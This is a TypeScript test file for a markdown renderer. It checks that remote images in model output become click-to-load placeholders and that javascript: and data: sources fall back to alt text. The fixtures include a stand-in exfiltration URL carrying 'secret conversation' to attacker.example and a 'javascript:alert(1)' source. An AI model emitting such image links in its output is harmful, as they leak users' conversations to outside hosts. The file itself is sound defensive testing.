import { test } from "node:test";
import assert from "node:assert/strict";
import * as React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import type { MarkdownOptions } from "./markdown";

// The repo tsconfig keeps JSX as "preserve" for Next, so the test runner (tsx)
// compiles markdown.tsx with the classic runtime, which expects a global React.
(globalThis as { React?: typeof React }).React = React;
const { decideImage, renderMarkdown } = await import("./markdown");
const { createElement, Fragment } = React;

function html(body: string, options?: MarkdownOptions): string {
  return renderToStaticMarkup(createElement(Fragment, null, ...renderMarkdown(body, options)));
}

const exfil = "https://attacker.example/pixel.png?q=secret%20conversation";

test("decideImage holds back remote images unless the caller trusts the text", () => {
  assert.equal(decideImage(exfil), "click-to-load");
  assert.equal(decideImage(exfil, { remoteImages: "click-to-load" }), "click-to-load");
  assert.equal(decideImage("HTTP://example.com/a.png"), "click-to-load");
  assert.equal(decideImage(exfil, { remoteImages: "show" }), "show");
});

test("decideImage falls back to alt text for anything but http(s)", () => {
  for (const src of ["javascript:alert(1)", "data:image/png;base64,AAAA", "/api/files/x", "//attacker.example/a.png"]) {
    assert.equal(decideImage(src), "alt-text", src);
    assert.equal(decideImage(src, { remoteImages: "show" }), "alt-text", src);
  }
});

test("model output renders a remote image as a placeholder that fetches nothing", () => {
  const out = html(`Here you go: ![chart](${exfil})`);
  assert.doesNotMatch(out, /<img/);
  assert.doesNotMatch(out, /\bsrc=/);
  assert.match(out, /<button type="button" class="md-img-gate"/);
  assert.match(out, /aria-label="Load image from attacker\.example: chart"/);
  assert.match(out, /md-img-gate__host">attacker\.example</);
});

test("placeholders are used inside lists, tables, quotes and headings too", () => {
  const body = [
    `- item ![a](${exfil})`,
    "",
    `> ![b](${exfil})`,
    "",
    `# ![c](${exfil})`,
    "",
    "| col |",
    "| --- |",
    `| ![d](${exfil}) |`
  ].join("\n");
  const out = html(body);
  assert.doesNotMatch(out, /<img/);
  assert.equal(out.match(/class="md-img-gate"/g)?.length, 4);
});

test("user-authored text keeps rendering remote images inline", () => {
  const out = html("![cat](https://images.example/cat.jpg)", { remoteImages: "show" });
  assert.match(out, /<img class="md-img" src="https:\/\/images\.example\/cat\.jpg" alt="cat" loading="lazy"\/>/);
  assert.doesNotMatch(out, /md-img-gate/);
});

test("a placeholder without alt text still names the host", () => {
  const out = html("![](https://cdn.example/x.png)");
  assert.match(out, /aria-label="Load image from cdn\.example"/);
  assert.doesNotMatch(out, /md-img-gate__alt/);
});

test("non-http image sources still render as alt text only", () => {
  const out = html("![label](javascript:void0)");
  assert.equal(out, "<p><span>label</span></p>");
});
